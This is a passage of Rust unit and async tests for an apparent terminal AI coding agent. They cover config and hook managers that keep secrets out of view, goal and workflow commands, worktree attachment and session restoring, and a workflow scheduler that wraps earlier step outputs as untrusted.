fn config_command_builds_safe_filtered_hub_rows() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        r#"[defaults]
provider = "safe"
model = "safe-model"

[providers.safe]
base_url = "https://safe.invalid/v1"
api_key = "literal-secret"
models = ["safe-model"]
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "safe-model".into(),
        provider: "safe".into(),
        display_name: "safe-model".into(),
    });

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Config,
            args: "provider".into(),
        },
        &sessions,
        &config,
        &store,
    );

    let hub = state.config_hub.unwrap();
    assert_eq!(hub.filter, "provider");
    assert!(hub.items.iter().any(|item| item.label == "Active profile"));
    assert!(hub.items.iter().any(|item| item.label == "Provider setup"));
    assert!(hub
        .items
        .iter()
        .any(|item| { item.label == "Delegated agent" && item.value == "same as current agent" }));
    assert!(hub.items.iter().any(|item| item.label == "Sandbox"));
    assert!(hub.items.iter().any(|item| item.label == "Context limits"));
    assert!(hub.items.iter().any(|item| item.label == "Hooks"));
    assert!(!format!("{hub:?}").contains("literal-secret"));
}

#[test]
fn hooks_command_opens_loading_manager_with_safe_filter_and_reload_request() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        r#"[[hooks]]
event = "pre_tool_use"
command = "printf secret-command-marker"
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Hooks,
            args: "tool".into(),
        },
        &sessions,
        &config,
        &store,
    );

    let manager = state.hook_manager.as_ref().unwrap();
    assert_eq!(manager.filter, "tool");
    assert!(manager.busy);
    assert!(manager.entries.is_empty());
    assert!(!format!("{manager:?}").contains("secret-command-marker"));
    assert!(matches!(
        state.hook_manager_request,
        Some(crate::app::HookManagerRequest {
            operation: crate::app::HookManagerOperation::Reload,
            ..
        })
    ));
}

#[test]
fn goal_commands_persist_start_pause_resume_and_clear_transitions() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# goal test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = temp.path().display().to_string();

    let run = |state: &mut AppState, args: &str| {
        execute_command_action(
            state,
            tui::commands::CommandAction {
                id: tui::commands::CommandId::Goal,
                args: args.into(),
            },
            &sessions,
            &config,
            &config_store,
        );
    };

    run(&mut state, "prove the bounded change --iterations 2");
    assert_eq!(
        state.goal_state.as_ref().map(|goal| goal.status),
        Some(goal::GoalStatus::Active)
    );
    assert!(state.goal_resume_requested);
    assert!(state.goal_continuation_prompt.is_some());

    run(&mut state, "pause");
    assert_eq!(
        state.goal_state.as_ref().map(|goal| goal.status),
        Some(goal::GoalStatus::Paused)
    );
    assert!(!state.goal_resume_requested);

    run(&mut state, "resume");
    assert_eq!(
        state.goal_state.as_ref().map(|goal| goal.status),
        Some(goal::GoalStatus::Active)
    );
    assert!(state.goal_resume_requested);

    run(&mut state, "clear");
    assert_eq!(
        state.goal_state.as_ref().map(|goal| goal.status),
        Some(goal::GoalStatus::Cleared)
    );
    let storage_key = state.current_session.as_ref().unwrap().id.to_string();
    let saved = sessions.load(&storage_key).unwrap();
    assert_eq!(
        saved.goal_state.map(|goal| goal.status),
        Some(goal::GoalStatus::Cleared)
    );
}

#[test]
fn workflow_command_validates_then_opens_cancel_first_preview() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path().canonicalize().unwrap();
    let config_path = root.join("config.toml");
    std::fs::write(&config_path, "# workflow command test\n").unwrap();
    std::fs::write(
            root.join("workflow.toml"),
            "version = 1\nid = \"daily\"\n[[steps]]\nid = \"verify\"\nprompt = \"Verify the workspace\"\ntools = []\n",
        )
        .unwrap();
    let store = ConfigStore::new(&config_path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(root.join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.display().to_string();
    state.workspace = crate::workspace::WorkspaceContext::from_primary(root.clone(), root);
    state.current_model = Some(ModelInfo {
        provider: config.defaults.provider.clone(),
        id: config.defaults.model.clone(),
        display_name: config.defaults.model.clone(),
    });

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Workflow,
            args: "run workflow.toml".into(),
        },
        &sessions,
        &config,
        &store,
    );

    let preview = state.workflow_preview.as_ref().unwrap();
    assert_eq!(preview.loaded.definition.id, "daily");
    assert!(!preview.run_selected);
    assert!(state.workflow_run.is_none());
    assert!(sessions.list().unwrap().is_empty());
}

#[test]
fn workflow_command_exposes_templates_tree_and_queues_builtin_preflight() {
    let temp = tempfile::tempdir().unwrap();
    let config = CaConfig::default_config();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();

    manage_workflow_command(&mut state, &config, &sessions, "templates");
    assert!(state.pager_content.contains("builtin:deep-research"));
    assert!(state.pager_content.contains("builtin:fact-check"));
    assert!(state.pager_content.contains("builtin:research-experiment"));

    manage_workflow_command(&mut state, &config, &sessions, "tree builtin:deep-research");
    assert!(state
        .pager_content
        .contains("Workflow tree · deep-research"));
    assert!(!state.pager_content.contains("Turn the user's request"));

    manage_workflow_command(
        &mut state,
        &config,
        &sessions,
        "run builtin:deep-research --output report.md",
    );
    assert!(state.workflow_builtin_busy);
    assert!(matches!(
        state.workflow_builtin_request.as_ref(),
        Some(request) if request.id == "deep-research"
    ));
    assert!(state.workflow_preview.is_none());
}

#[test]
fn builtin_fact_check_juror_request_excludes_ambient_and_prior_juror_messages() {
    let loaded = workflow::builtin_template("fact-check").unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.messages = [
        (Role::User, "material under review"),
        (Role::Assistant, "prior juror secret verdict"),
    ]
    .into_iter()
    .map(|(role, content)| Message {
        retrieved_spans: Some(Vec::new()),
        role,
        content: content.into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    })
    .collect();
    state.workflow_run = Some(workflow::WorkflowRun::start(
        &loaded,
        "juror".into(),
        "b".into(),
        chrono::Utc::now(),
    ));
    let juror = workflow::WorkflowExecutionContext {
        step_id: "juror-b".into(),
        provider: "juror".into(),
        model: "b".into(),
        tools: Some(std::collections::HashSet::new()),
        grants: Vec::new(),
    };
    assert!(projected_model_request_context(&state, Some(&juror)).is_empty());

    let report = workflow::WorkflowExecutionContext {
        step_id: "report".into(),
        ..juror
    };
    let report_context = projected_model_request_context(&state, Some(&report));
    assert_eq!(report_context.len(), 2);
    assert!(report_context[1]
        .content
        .contains("prior juror secret verdict"));
}

#[test]
fn workflow_command_respects_bare_and_goal_exclusion_without_loading() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    let config = CaConfig::default_config();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);

    manage_workflow_command(&mut state, &config, &sessions, "run missing.toml");
    assert!(state.workflow_preview.is_none());
    assert!(state.status_message.as_deref().unwrap().contains("bare"));

    state.active_profile = runtime::ActiveProfile::Default;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    state.goal_state = Some(
        goal::GoalState::start(
            "active goal".into(),
            goal::GoalLimits::from_config(goal::GoalConfig::default()).unwrap(),
            chrono::Utc::now(),
        )
        .unwrap(),
    );
    manage_workflow_command(&mut state, &config, &sessions, "run missing.toml");
    assert!(state.workflow_preview.is_none());
    assert!(state.status_message.as_deref().unwrap().contains("goal"));
    assert!(!config_path.exists());
}

#[test]
fn worktree_command_parses_actions_and_enforces_bare_and_busy_guards() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    manage_worktree_command(&mut state, "status deadbeef");
    assert!(matches!(
        state.worktree_request.as_ref().map(|request| &request.action),
        Some(worktree::WorktreeAction::Status { id }) if id == "deadbeef"
    ));

    state.worktree_request = None;
    state.worktree_busy = false;
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    manage_worktree_command(&mut state, "create review HEAD");
    assert!(state.worktree_request.is_none());
    assert!(state.status_message.as_deref().unwrap().contains("bare"));

    state.active_profile = runtime::ActiveProfile::Default;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    state.turn_lifecycle.begin();
    manage_worktree_command(&mut state, "attach deadbeef");
    assert!(state.worktree_request.is_none());
    assert!(state.status_message.as_deref().unwrap().contains("idle"));

    state.turn_lifecycle.reset();
    manage_worktree_command(&mut state, "create invalid extra arguments");
    assert!(state.worktree_request.is_none());
    assert!(state.status_message.as_deref().unwrap().contains("Usage"));
}

#[test]
fn worktree_attachment_updates_workspace_and_session_but_exports_portably() {
    let home = tempfile::tempdir().unwrap();
    let launch = tempfile::tempdir().unwrap();
    let attached = tempfile::tempdir().unwrap();
    let paths = runtime::RuntimePaths::from_home(home.path());
    let config = CaConfig::default_config();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(launch.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.current_session = Some(session::SessionV2::new(
        "worktree session",
        state.cwd.clone(),
        "local",
        "model",
        Vec::new(),
    ));
    let id = uuid::Uuid::new_v4();
    let record = worktree::WorktreeRecord {
        id,
        label: "review".into(),
        repository_root: launch.path().canonicalize().unwrap(),
        path: attached.path().canonicalize().unwrap(),
        branch: format!("ca/review-{}", &id.simple().to_string()[..8]),
        base_commit: "0".repeat(40),
        git_common_dir: launch.path().canonicalize().unwrap(),
        created_at: chrono::Utc::now(),
    };
    let context =
        workspace::WorkspaceContext::from_primary(record.path.clone(), record.path.clone());

    apply_worktree_attachment(&mut state, &config, &paths, record.clone(), context).unwrap();

    assert_eq!(state.workspace.primary().unwrap().path, record.path);
    assert_eq!(state.cwd, record.path.to_string_lossy());
    assert_eq!(
        state.attached_worktree.as_ref().map(|value| value.id),
        Some(id)
    );
    assert_eq!(
        state
            .current_session
            .as_ref()
            .and_then(|session| session.attached_worktree.as_ref())
            .map(|value| value.id),
        Some(id)
    );
    assert!(portable_session_snapshot(&state)
        .attached_worktree
        .is_none());

    let sessions = session::SessionStore::new(home.path().join("sessions"));
    let saved_id = save_current_session(&mut state, &sessions).unwrap();
    assert_eq!(
        sessions
            .load(&saved_id.to_string())
            .unwrap()
            .attached_worktree
            .map(|value| value.id),
        Some(id)
    );
}

#[test]
fn resumed_completed_plan_shows_the_review_card() {
    let launch = tempfile::tempdir().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(launch.path()).unwrap();
    let mut loaded = session::SessionV2::new(
        "testing",
        launch.path().to_string_lossy(),
        "xai-oauth",
        "grok-4.7",
        Vec::new(),
    );
    let route = agent::subagent::AgentRoute {
        provider: "xai-oauth".into(),
        model: "grok-4.7".into(),
    };
    plan_workflow::apply_action(
        &mut loaded.work_state,
        plan_workflow::PlanWorkflowArgs::Start {
            goal: "testing".into(),
            participants: Vec::new(),
            steps: vec![plan_workflow::WorkflowStep {
                role: plan_workflow::WorkflowRole::Author,
                participant: "focused-author".into(),
                route: Some(route.clone()),
                instructions: String::new(),
                evidence: None,
            }],
            review_loop: None,
            implementation: None,
        },
        &route,
        None,
    )
    .unwrap();
    {
        let workflow = loaded.work_state.plan_workflow.as_mut().unwrap();
        workflow.status = plan_workflow::WorkflowStatus::Completed;
        workflow.steps[0].status = plan_workflow::WorkflowStageStatus::Completed;
    }
    loaded
        .work_state
        .apply_model_mutation(work::WorkMutation::Propose {
            expected_revision: loaded.work_state.revision(),
            title: "Resolve the testing target".into(),
            body: Some("Ready for review".into()),
            tasks: vec!["Resolve the testing target".into()],
        })
        .unwrap();
    apply_loaded_session(&mut state, loaded);
    assert!(
        state.plan_proposal.is_some(),
        "a completed grok plan was saved but the review card was not restored"
    );
}

#[test]
fn restoring_worktree_session_queues_registry_attach_without_trusting_saved_path() {
    let launch = tempfile::tempdir().unwrap();
    let missing = launch.path().join("untrusted-missing-worktree");
    let id = uuid::Uuid::new_v4();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(launch.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    let launch_root = state.workspace.primary().unwrap().path.clone();
    let mut loaded = session::SessionV2::new(
        "attached",
        missing.to_string_lossy(),
        "local",
        "model",
        Vec::new(),
    );
    loaded.attached_worktree = Some(worktree::WorktreeAttachment { id });

    apply_loaded_session(&mut state, loaded);

    assert_eq!(state.workspace.primary().unwrap().path, launch_root);
    assert!(state.attached_worktree.is_none());
    assert!(state.worktree_busy);
    assert!(matches!(
        state.worktree_request.as_ref().map(|request| &request.action),
        Some(worktree::WorktreeAction::Attach { id: queued }) if queued == &id.to_string()
    ));
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("validated worktree"));
}

#[test]
fn resumed_foreign_import_uses_the_current_configured_route() {
    let workspace = tempfile::tempdir().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(workspace.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.current_model = Some(ModelInfo {
        provider: "current-provider".into(),
        id: "current-model".into(),
        display_name: "Current".into(),
    });
    let mut loaded = session::SessionV2::new(
        "Imported",
        workspace.path().to_string_lossy(),
        "stale-provider",
        "stale-model",
        Vec::new(),
    );
    loaded.import_provenance = Some(session::ImportProvenance {
        source: session::ForeignTranscriptSource::Codex,
        source_label: "history.jsonl".into(),
        source_session_digest: "a".repeat(64),
        message_count: 0,
        skipped_items: 0,
        learning_eligible: false,
        imported_at: chrono::Utc::now(),
    });

    apply_loaded_session(&mut state, loaded);

    let current = state.current_model.as_ref().unwrap();
    assert_eq!(
        (current.provider.as_str(), current.id.as_str()),
        ("current-provider", "current-model")
    );
    let loaded = state.current_session.as_ref().unwrap();
    assert_eq!(
        (loaded.provider.as_str(), loaded.model.as_str()),
        ("current-provider", "current-model")
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("current ca route"));
}

#[test]
fn failed_restored_attachment_keeps_and_records_the_current_workspace() {
    let home = tempfile::tempdir().unwrap();
    let current = tempfile::tempdir().unwrap();
    let paths = runtime::RuntimePaths::from_home(home.path());
    let sessions = session::SessionStore::new(home.path().join("sessions"));
    let config = CaConfig::default_config();
    let current_id = uuid::Uuid::new_v4();
    let target_id = uuid::Uuid::new_v4();
    let current_record = worktree::WorktreeRecord {
        id: current_id,
        label: "current".into(),
        repository_root: current.path().canonicalize().unwrap(),
        path: current.path().canonicalize().unwrap(),
        branch: format!("ca/current-{}", &current_id.simple().to_string()[..8]),
        base_commit: "0".repeat(40),
        git_common_dir: current.path().canonicalize().unwrap(),
        created_at: chrono::Utc::now(),
    };
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(current.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.attached_worktree = Some(current_record);
    let mut loaded =
        session::SessionV2::new("target", "/untrusted/target", "local", "model", Vec::new());
    loaded.attached_worktree = Some(worktree::WorktreeAttachment { id: target_id });
    apply_loaded_session(&mut state, loaded);
    let generation = state.worktree_generation;

    apply_worktree_task_result(
        &mut state,
        &config,
        &paths,
        &sessions,
        WorktreeTaskResult {
            generation,
            outcome: WorktreeTaskOutcome::Attached(Err("record missing".into())),
        },
    );

    assert_eq!(
        state.attached_worktree.as_ref().map(|record| record.id),
        Some(current_id)
    );
    assert_eq!(
        state
            .current_session
            .as_ref()
            .and_then(|session| session.attached_worktree.as_ref())
            .map(|attachment| attachment.id),
        Some(current_id)
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("current workspace remains active"));
}

#[test]
fn attached_worktree_becomes_the_exact_workflow_definition_root() {
    let home = tempfile::tempdir().unwrap();
    let launch = tempfile::tempdir().unwrap();
    let attached = tempfile::tempdir().unwrap();
    std::fs::write(
            attached.path().join("workflow.toml"),
            "version = 1\nid = \"attached-flow\"\n[[steps]]\nid = \"verify\"\nprompt = \"Verify attached workspace\"\ntools = []\n",
        )
        .unwrap();
    let paths = runtime::RuntimePaths::from_home(home.path());
    let config = CaConfig::default_config();
    let config_store = ConfigStore::new(home.path().join("config.toml"));
    let sessions = session::SessionStore::new(home.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(launch.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    let id = uuid::Uuid::new_v4();
    let record = worktree::WorktreeRecord {
        id,
        label: "workflow".into(),
        repository_root: launch.path().canonicalize().unwrap(),
        path: attached.path().canonicalize().unwrap(),
        branch: format!("ca/workflow-{}", &id.simple().to_string()[..8]),
        base_commit: "0".repeat(40),
        git_common_dir: launch.path().canonicalize().unwrap(),
        created_at: chrono::Utc::now(),
    };
    let context =
        workspace::WorkspaceContext::from_primary(record.path.clone(), record.path.clone());
    apply_worktree_attachment(&mut state, &config, &paths, record, context).unwrap();

    manage_workflow_command(&mut state, &config, &sessions, "run workflow.toml");

    let loaded = state.workflow_preview.as_ref().unwrap();
    assert_eq!(loaded.loaded.definition.id, "attached-flow");
    assert_eq!(
        workflow_definition_path(&state, "workflow.toml"),
        attached
            .path()
            .canonicalize()
            .unwrap()
            .join("workflow.toml")
            .to_string_lossy()
    );
    assert!(!config_store.path().exists());
}

#[tokio::test]
async fn workflow_step_request_is_transient_exact_route_and_tool_restricted() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "workflow-provider".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "${CA_WFL070_INTENTIONALLY_MISSING}".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["workflow-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "workflow-provider".into();
    config.defaults.model = "workflow-model".into();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "workflow-provider".into(),
        id: "workflow-model".into(),
        display_name: "workflow-model".into(),
    });
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "canonical history marker".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.workflow_execution = Some(crate::workflow::WorkflowExecutionContext {
        step_id: "verify".into(),
        provider: "workflow-provider".into(),
        model: "workflow-model".into(),
        tools: Some(["read_file".to_string()].into_iter().collect()),
        grants: Vec::new(),
    });
    state.workflow_control_prompt = Some(crate::workflow::WorkflowControlPrompt::new(
        "workflow-only prompt marker".into(),
    ));
    let canonical_before = serde_json::to_string(&state.messages).unwrap();
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();

    let snapshot = state.request_store.snapshot().unwrap();
    assert_eq!(snapshot.kind, crate::request::RequestKind::WorkflowStep);
    assert_eq!(snapshot.provider, "workflow-provider");
    assert_eq!(snapshot.model, "workflow-model");
    assert_eq!(
        snapshot
            .schemas
            .iter()
            .map(|schema| schema.name.as_str())
            .collect::<Vec<_>>(),
        vec!["read_file"]
    );
    assert!(snapshot
        .messages
        .iter()
        .any(|message| message.content.contains("workflow-only prompt marker")));
    assert_eq!(
        serde_json::to_string(&state.messages).unwrap(),
        canonical_before
    );
    assert_eq!(
        state.usage_ledger.lock().unwrap().snapshot().records[0].kind,
        usage::UsageKind::WorkflowStep
    );
}

#[tokio::test]
async fn workflow_scheduler_runs_dependency_chain_and_persists_bounded_outputs() {
    let (base_url, captured) = test_provider_sequence(vec![
        ("200 OK", btw_complete_stream("FIRST RESULT")),
        ("200 OK", btw_complete_stream("SECOND RESULT")),
    ])
    .await;
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url,
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["workflow-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "workflow-model".into();
    let loaded = crate::workflow::LoadedWorkflow {
        pause_before_run: false,
        agent_budget: 1024,
        definition: crate::workflow::WorkflowDefinition {
            version: 1,
            id: "chain".into(),
            title: "Chain".into(),
            steps: vec![
                crate::workflow::WorkflowStep {
                    id: "first".into(),
                    depends_on: Vec::new(),
                    prompt: "Produce the first result".into(),
                    model: Some("local/workflow-model".into()),
                    tools: Some(Vec::new()),
                    grants: Vec::new(),
                    retry: crate::workflow::WorkflowRetryPolicy::default(),
                    output: Some("first_result".into()),
                    evidence: vec![crate::workflow::WorkflowEvidenceGate::AssistantOutput],
                    when: None,
                    command: None,
                    requires_transcript_of: None,
                },
                crate::workflow::WorkflowStep {
                    id: "second".into(),
                    depends_on: vec!["first".into()],
                    prompt: "Use the dependency result".into(),
                    model: None,
                    tools: Some(Vec::new()),
                    grants: Vec::new(),
                    retry: crate::workflow::WorkflowRetryPolicy::default(),
                    output: Some("second_result".into()),
                    evidence: vec![crate::workflow::WorkflowEvidenceGate::AssistantOutput],
                    when: None,
                    command: None,
                    requires_transcript_of: None,
                },
            ],
        }
        .validate()
        .unwrap(),
        relative_path: "workflow.toml".into(),
        digest: "0123456789abcdef".into(),
    };
    let temp = tempfile::tempdir().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = temp.path().display().to_string();
    state.workspace = crate::workspace::WorkspaceContext::from_primary(
        temp.path().to_path_buf(),
        temp.path().to_path_buf(),
    );
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "workflow-model".into(),
        display_name: "workflow-model".into(),
    });
    state.workflow_loaded = Some(loaded.clone());
    state.workflow_run = Some(crate::workflow::WorkflowRun::start(
        &loaded,
        "local".into(),
        "workflow-model".into(),
        chrono::Utc::now(),
    ));
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    for (index, expected) in ["FIRST RESULT", "SECOND RESULT"].into_iter().enumerate() {
        if index == 0 {
            start_next_workflow_step(&mut state, &config, &sessions, &tx, &mut handle).unwrap();
        }
        handle.take().unwrap().await.unwrap();
        loop {
            match tokio::time::timeout(std::time::Duration::from_secs(2), rx.recv())
                .await
                .unwrap()
                .unwrap()
            {
                StreamMsg::PromptToolsPrepared { tools, .. } => {
                    if let Some(prompt) = state.active_turn_prompt.as_mut() {
                        prompt.canonical_tools = Some(tools);
                    }
                }
                StreamMsg::ContextPrepared(breakdown, tool_names, _) => {
                    state.context_breakdown = Some(breakdown);
                    state.active_tool_names = tool_names.into_iter().collect();
                }
                StreamMsg::Delta(delta, _) => handle_stream_delta(&mut state, delta),
                StreamMsg::Finish(_) => break,
                StreamMsg::HarnessPrepared(snapshot, _) => {
                    state.outcome_tracker.set_runtime_harness(snapshot)
                }
                StreamMsg::RecoveryPrepared(frozen, generation) => {
                    assert!(frozen.prepared.tools.is_empty());
                    capture_recovery_request(&mut state, *frozen, generation);
                }
                StreamMsg::RecoveryTurnRetired {
                    session_id,
                    turn_id,
                    warning,
                } => {
                    state.recovery_retiring.remove(&turn_id);
                    apply_recovery_retirement(&mut state, session_id, turn_id, warning);
                }
                StreamMsg::AwaitingProvider(_) => {}
                _ => panic!("unexpected workflow stream event"),
            }
        }
        finish_active_usage(&state, usage::UsageOutcome::Completed);
        let streaming = state.streaming.take().unwrap();
        assert_eq!(streaming.content, expected);
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: streaming.content.clone(),
            tool_calls: None,
            thinking: streaming.thinking,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
        assert!(advance_workflow_after_response(
            &mut state,
            &config,
            &sessions,
            &tx,
            &mut handle,
            &streaming.content,
        ));
    }

    let run = state.workflow_run.as_ref().unwrap();
    assert_eq!(run.status, crate::workflow::WorkflowRunStatus::Complete);
    assert_eq!(run.steps[0].output.as_deref(), Some("FIRST RESULT"));
    assert_eq!(run.steps[1].output.as_deref(), Some("SECOND RESULT"));
    assert!(state
        .messages
        .iter()
        .all(|message| !message.content.contains("Execute declarative workflow")));
    let requests = captured.await.unwrap();
    assert_eq!(requests.len(), 2);
    let first = String::from_utf8_lossy(&requests[0]);
    let second = String::from_utf8_lossy(&requests[1]);
    assert!(first.contains("Produce the first result"));
    assert!(!first.contains("BEGIN UNTRUSTED OUTPUT"));
    assert!(second.contains("Use the dependency result"));
    assert!(second.contains("BEGIN UNTRUSTED OUTPUT first_result"));
    assert!(second.contains("FIRST RESULT"));
    assert!(!first.contains("\"tools\""));
    assert!(!second.contains("\"tools\""));
    let storage_key = state.current_session.as_ref().unwrap().id.to_string();
    assert_eq!(
        sessions
            .load(&storage_key)
            .unwrap()
            .workflow_run
            .unwrap()
            .status,
        crate::workflow::WorkflowRunStatus::Complete
    );
}

#[test]
fn hook_manager_reload_and_toggle_return_only_safe_state() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    let secret_marker = "SECRET-HOOK-COMMAND-MARKER";
    std::fs::write(
            &path,
            format!(
                "# preserved\n[[hooks]]\nevent = \"pre_tool_use\"\ncommand = \"printf {secret_marker}\"\nenabled = true # enabled comment\n"
            ),
        )
        .unwrap();
    let store = ConfigStore::new(&path);
    let runner = hooks::HookRunner::new(Vec::new(), sandbox::SandboxMode::PolicyOnly);
    let loaded = perform_hook_manager_reload(&store, &runner).unwrap();
    assert_eq!(loaded.snapshot.entries.len(), 1);
    assert!(!format!("{:?}", loaded.snapshot).contains(secret_marker));

    let toggled =
        perform_hook_manager_toggle(&store, &runner, 0, hooks::HookEvent::PreToolUse, false)
            .unwrap();
    assert!(!toggled.snapshot.entries[0].enabled);
    let raw = std::fs::read_to_string(&path).unwrap();
    assert!(raw.contains("# preserved"));
    assert!(raw.contains("enabled = false # enabled comment"));

    std::fs::write(
        &path,
        format!("[[hooks]]\nevent = \"unknown\"\ncommand = \"printf {secret_marker}\"\n"),
    )
    .unwrap();
    let error = match perform_hook_manager_reload(&store, &runner) {
        Ok(_) => panic!("invalid hook config unexpectedly reloaded"),
        Err(error) => error,
    };
    assert_eq!(
        error,
        "Could not reload hooks; fix config.toml and press Shift+R"
    );
    assert!(!error.contains(secret_marker));
}

#[test]
fn keymap_and_history_commands_open_safe_state_and_saved_binding_reloads() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(&path, "# preserved\n").unwrap();
    let store = ConfigStore::new(&path);
    let mut config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.input_history = vec!["one prompt".into(), "two prompt".into()];

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Keymap,
            args: "history".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.keymap_hub.as_ref().unwrap().filter, "history");

    let result = perform_keymap_save(
        &store,
        keymap::KeyAction::HistorySearch,
        Some(&"ctrl+x ctrl+h".parse().unwrap()),
    );
    apply_keymap_save_result(&mut state, &mut config, result);
    assert_eq!(
        state
            .keymap
            .display_binding(keymap::KeyAction::HistorySearch),
        "Ctrl+X Ctrl+H"
    );
    assert!(state
        .keymap_customized
        .contains(&keymap::KeyAction::HistorySearch));
    assert!(std::fs::read_to_string(&path)
        .unwrap()
        .contains("# preserved"));

    state.keymap_hub = None;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::History,
            args: "two".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.history_search.as_ref().unwrap().filter, "two");
}

#[test]
fn prompt_stash_commands_swap_text_and_force_attachment_revalidation() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path().canonicalize().unwrap();
    let config_path = root.join("config.toml");
    std::fs::write(&config_path, "# preserved\n").unwrap();
    let store = ConfigStore::new(&config_path);
    let mut config = store.load().unwrap();
    let sessions = session::SessionStore::new(root.join("sessions"));
    let attachment = root.join("note.txt");
    std::fs::write(&attachment, "first\nsecond\n").unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::from_primary(root.clone(), root.clone());
    state.cwd = root.display().to_string();
    state.prompt_stash_store =
        prompt_stash::PromptStashStore::for_profile(&root, &root.join("profile"), true).unwrap();
